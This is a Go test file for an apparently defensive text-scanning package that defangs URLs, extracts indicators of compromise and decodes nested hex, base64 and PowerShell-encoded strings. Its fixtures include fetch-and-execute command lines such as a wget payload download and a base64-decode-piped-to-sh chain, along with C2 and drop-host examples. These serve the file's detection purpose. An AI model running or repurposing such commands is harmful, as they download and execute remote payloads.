package textscan

import (
	"encoding/base64"
	"encoding/hex"
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

func TestDefang(t *testing.T) {
	for name, tc := range map[string]struct{ in, want string }{
		"url":           {"wget http://files.example.com/a.sh", "wget hxxp://files[.]example[.]com/a.sh"},
		"https with ip": {"https://192.0.2.1:8443/x", "hxxps://192[.]0[.]2[.]1:8443/x"},
		"ftp":           {"ftp://192.0.2.1/x", "fxp://192[.]0[.]2[.]1/x"},
		"other scheme":  {"stratum+tcp://pool.example.com:3333", "stratum+tcp[://]pool[.]example[.]com:3333"},
		"nested url":    {"http://a.example/?u=http://b.example/", "hxxp://a[.]example/?u=http[://]b[.]example/"},
		"bare ip":       {"ping 198.51.100.7", "ping 198[.]51[.]100[.]7"},
		"bare domain":   {"host evil.example.org now", "host evil[.]example[.]org now"},
		"file name":     {"sh run.sh && python a.py", "sh run.sh && python a.py"},
	} {
		t.Run(name, func(t *testing.T) {
			got := Defang(tc.in)
			assert.Equal(t, tc.want, got)
			assert.Equal(t, got, Defang(got), "defanging twice changes nothing")
			assert.Equal(t, tc.in, Refang(got))
		})
	}
}

func TestExtract(t *testing.T) {
	eth := "0x" + strings.Repeat("ab12", 10)
	text := "curl http://drop.example.com/x.sh; ping 203.0.113.9; ping 127.0.0.1; ping 999.1.1.1\n" +
		"wallet " + eth + " c2.example.net 2001:db8::1 run.sh http://drop.example.com/x.sh"
	assert.ElementsMatch(t, []IOC{
		{KindURL, "hxxp://drop[.]example[.]com/x.sh"},
		{KindDomain, "drop[.]example[.]com"},
		{KindDomain, "c2[.]example[.]net"},
		{KindIP, "203[.]0[.]113[.]9"},
		{KindIP, "2001[:]db8[:][:]1"},
		{KindWallet, eth},
	}, Extract(text, 100))

	assert.Len(t, Extract(text, 2), 2, "the limit is honoured")
	assert.Empty(t, Extract("", 10))
}

func TestExtract_URLHostForms(t *testing.T) {
	assert.Equal(t, []IOC{
		{KindURL, "hxxp://user@192[.]0[.]2[.]5:80/a"},
		{KindIP, "192[.]0[.]2[.]5"},
	}, Extract("http://user@192.0.2.5:80/a", 10))
	assert.Contains(t, Extract("http://[2001:db8::2]/a", 10), IOC{KindIP, "2001[:]db8[:][:]2"})
}

func TestGroups(t *testing.T) {
	var text strings.Builder
	for range 3 {
		for _, host := range []string{"a", "b", "c", "d"} {
			text.WriteString("http://" + host + ".example/x ")
		}
	}
	text.WriteString("ping 198.51.100.7, write to Ops.Team@Mail.Example.COM or nobody@host.local")
	groups := NewGroups(3)
	groups.Add(text.String())
	groups.Add(text.String())
	assert.Equal(t, []string{"hxxp://a[.]example/x", "hxxp://b[.]example/x", "hxxp://c[.]example/x"}, groups.Values(KindURL))
	assert.Equal(t, []string{"a[.]example", "b[.]example", "c[.]example"}, groups.Values(KindDomain))
	assert.Equal(t, []string{"198[.]51[.]100[.]7"}, groups.Values(KindIP), "not pushed out by the URLs")
	assert.Equal(t, []string{"Ops.Team@mail[.]example[.]com"}, groups.Values(KindEmail))
	assert.Empty(t, groups.Values(KindWallet))
	assert.NotContains(t, Extract("ops@mail.example.com", 10), IOC{KindEmail, "ops@mail[.]example[.]com"})
}

func TestDecode_NestedLayers(t *testing.T) {
	inner := "wget http://192.0.2.1/payload -O /tmp/x"
	once := base64.StdEncoding.EncodeToString([]byte(inner))
	twice := hex.EncodeToString([]byte("echo " + once + " | base64 -d | sh"))

	layers := Decode("eval "+twice, 10)
	require.Len(t, layers, 2)
	assert.Equal(t, 1, layers[0].Depth)
	assert.Equal(t, EncodingHex, layers[0].Encoding)
	assert.Equal(t, 2, layers[1].Depth)
	assert.Equal(t, EncodingBase64, layers[1].Encoding)
	assert.Equal(t, inner, string(layers[1].Data))
}

func TestDecode_DepthIsBounded(t *testing.T) {
	payload := "echo a synthetic payload"
	for range 6 {
		payload = base64.StdEncoding.EncodeToString([]byte("run " + payload))
	}
	assert.Len(t, Decode(payload, 100), maxDecodeDepth)
}

func TestDecode_Forms(t *testing.T) {
	assert.Equal(t, "/bin/sh", string(Decode(`printf '\x2f\x62\x69\x6e\x2f\x73\x68'`, 5)[0].Data))

	var wide []byte
	for _, b := range []byte("Write-Host synthetic") {
		wide = append(wide, b, 0)
	}
	layers := Decode("powershell -enc "+base64.StdEncoding.EncodeToString(wide), 5)
	require.NotEmpty(t, layers)
	assert.Equal(t, "Write-Host synthetic", string(layers[0].Data))

	// A hash is valid hex and base64 but decodes to noise.
	assert.Empty(t, Decode("e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855", 5))
	assert.Len(t, Decode(strings.Repeat(base64.StdEncoding.EncodeToString([]byte("first synthetic text"))+" ", 3), 5), 1, "duplicates count once")
}

func TestStrings(t *testing.T) {
	data := []byte("\x00\x01short\x00a longer string\x00\x00w\x00i\x00d\x00e\x00s\x00t\x00r\x00\x00")
	found, truncated := Strings(data, 6, 1000)
	assert.False(t, truncated)
	assert.Contains(t, found, "a longer string")
	assert.Contains(t, found, "widestr")
	assert.NotContains(t, found, "short")

	found, truncated = Strings([]byte("abcdefgh\x00ijklmnop\x00"), 6, 10)
	assert.True(t, truncated)
	assert.Equal(t, []string{"abcdefgh"}, found)
}

func TestClean(t *testing.T) {
	assert.Equal(t, "a\ufffd[31mb\n\tc", Clean("a\x1b[31mb\n\tc", 100))
	assert.Equal(t, "a\ufffdb", Clean("a\u202eb", 100), "bidirectional overrides are removed")
	assert.Equal(t, "ab", Clean("abcdef", 2))
	assert.Equal(t, "a", Clean("aé", 2), "characters are never split")
}

func TestIsText(t *testing.T) {
	assert.True(t, IsText([]byte("#!/bin/sh\necho ok\n")))
	assert.False(t, IsText(nil))
	assert.False(t, IsText([]byte{0xff, 0xfe, 0x00}))
	assert.False(t, IsText([]byte("ab\x00\x01\x02")))
}
